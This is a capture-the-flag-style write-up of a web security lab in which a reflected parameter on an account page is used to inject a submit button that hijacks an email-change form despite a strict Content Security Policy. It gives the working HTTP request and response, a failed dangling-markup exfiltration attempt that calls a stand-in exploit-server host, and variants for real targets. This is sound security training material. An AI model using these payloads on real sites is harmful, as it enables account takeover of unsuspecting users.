# LAB: Reflected XSS into a very strict CSP with dangling markup attack

|                             |                                                                                                                                 |
| --------------------------- | ------------------------------------------------------------------------------------------------------------------------------ |
| **Topic**                   | Cross-site scripting (XSS) / Content Security Policy (CSP)                                                                     |
| **Difficulty**              | Practitioner                                                                                                                   |
| **Date**                    | 2026-12-01                                                                                                                     |
| **Time**                    | ~40m                                                                                                                           |
| **Solved without solution** | yes                                                                                                                             |
| **Link**                    | [lab-very-strict-csp-with-dangling-markup-attack](https://portswigger.net/web-security/cross-site-scripting/content-security-policy/lab-very-strict-csp-with-dangling-markup-attack) |

## 1. Objective

Bypass a strict Content Security Policy (CSP) that blocks arbitrary JavaScript execution by exploiting an HTML reflection vulnerability in the account management parameter, injecting an arbitrary submit button to hijack the victim's form submission and modify their account email address.

## 2. Surface

- Profile / Account page (`/my-account?email=...`).
- Reflected parameter: `email` reflected unsanitized inside an HTML context within the form scope.
- Anti-CSRF protection: Hidden input `<input type="hidden" name="csrf" value="...">`.
- CSP Policy: Strict policy enforcing script nonces/origin restrictions, preventing inline `<script>` execution and event handlers.

## 3. Hypothesis

If the `email` query parameter on `/my-account` is reflected directly into the DOM inside or near the account update form without HTML entity encoding, an attacker can break out of the reflection context (`">`) and inject a customized `<button type="submit">`. When an administrative user accesses the crafted link and clicks the injected button, the browser will submit the enclosed form using the attacker's pre-filled email address alongside the victim's valid, ambient anti-CSRF token.

## 4. Payload that worked

Request:
```http
GET /my-account?email=hacker@evil-user.net%22%3E%3Cbutton%20class=%22button%22%20type=%22submit%22%3E%20Click%20me%20%3C/button HTTP/2
Host: 0a1a006b03db066680d8034400e000fd.web-security-academy.net
Cookie: session=nMwOL9aC7xzGQa7QP77tcsIIGHC6sRHg
Sec-Ch-Ua: "Not:A-Brand";v="8", "Chromium";v="156"
Sec-Ch-Ua-Mobile: ?0
Sec-Ch-Ua-Platform: "Linux"
Accept-Language: en-US,en;q=0.9
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/156.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Sec-Fetch-Site: none
Sec-Fetch-Mode: navigate
Sec-Fetch-User: ?1
Sec-Fetch-Dest: document
Accept-Encoding: gzip, deflate, br
Priority: u=0, i

----?email=hacker@evil-user.net"><button class="button" type="submit"> Click me </button---
```

Response:
```http
HTTP/2 200 OK
Content-Type: text/html; charset=utf-8
Cache-Control: no-cache
Content-Security-Policy: default-src 'self';object-src 'none'; style-src 'self'; script-src 'self'; img-src 'self'; base-uri 'none';
X-Frame-Options: SAMEORIGIN
Content-Length: 6805
<form class="login-form" name="change-email-form" action="/my-account/change-email" method="POST">
  <label>Email</label>
  <input required type="email" name="email" value="hacker@evil-user.net">
  <button class="button" type="submit"> Click me </button">
  <input required type="hidden" name="csrf" value="ArN8ULxhzdCtF3vzOvkWkEwrwziQDYBk">
  <button class='button' type='submit'> Update email </button>
</form>
```
## 5. Why it works

1. **HTML Reflection Breakout:** The `">` sequence successfully escapes the attribute/tag context where the `email` parameter is reflected on the `/my-account` page.
2. **CSP Bypass via Non-Script HTML Injection:** Because the payload relies strictly on HTML tags (`<button>`) rather than executable JavaScript (`<script>` or event handlers), the strict Content Security Policy does not block the element rendering.
3. **Form Context Hijacking:** The injected submit button binds to the existing HTML `<form>` on the page. Clicking it triggers a standard browser form submission containing the injected `email` parameter value and the victim's valid hidden `csrf` token automatically attached by the DOM.

## 6. What I tried that failed

- Injecting inline JavaScript (`<script>` or `<img src=x onerror=...`) failed because the application's strict Content Security Policy blocked execution due to missing valid script nonces.
- Attempting external OAST exfiltration via dangling markup (`<img src="https://exploit-server/log?a=`) was restricted by the CSP's resource policies and structural layout.

## 7. In a real target (bounty translation)

- Where it shows up: User account settings, profile update pages, or pre-filled input forms protected by strict CSPs where input parameters are reflected raw into HTML element contexts.
- Quick detection: Testing if parameter reflections allow HTML element injection (`"><h1>test</h1>`) inside form tags, even when JavaScript execution is completely neutered by CSP.
- Impact: Unauthorized account state change (e.g., email/profile modification leading to Account Takeover) by tricking a user into clicking an injected control.
- In the report: Document the parameter reflection vulnerability, explain the CSP bypass via raw HTML form injection, provide the click-driven exploit proof of concept, and recommend applying context-aware HTML entity encoding to all reflected parameters.

## 8. Bypass / variants noticed

- Injecting an unclosed `<form action="...">` or `<button form="id">` attribute to redirect the submission targeting external or secondary endpoints.
- Using dangling markup tags (like `<a href="...">` or `<meta>`) to capture trailing HTML contents when form hijacking is not directly possible.

## 9. Takeaway

A strict Content Security Policy neutralizes JavaScript execution, but it does not fix underlying HTML injection vulnerabilities. If user input can alter the DOM structure inside a `<form>`, attackers can hijack legitimate interface controls and anti-CSRF tokens without running a single line of JavaScript.
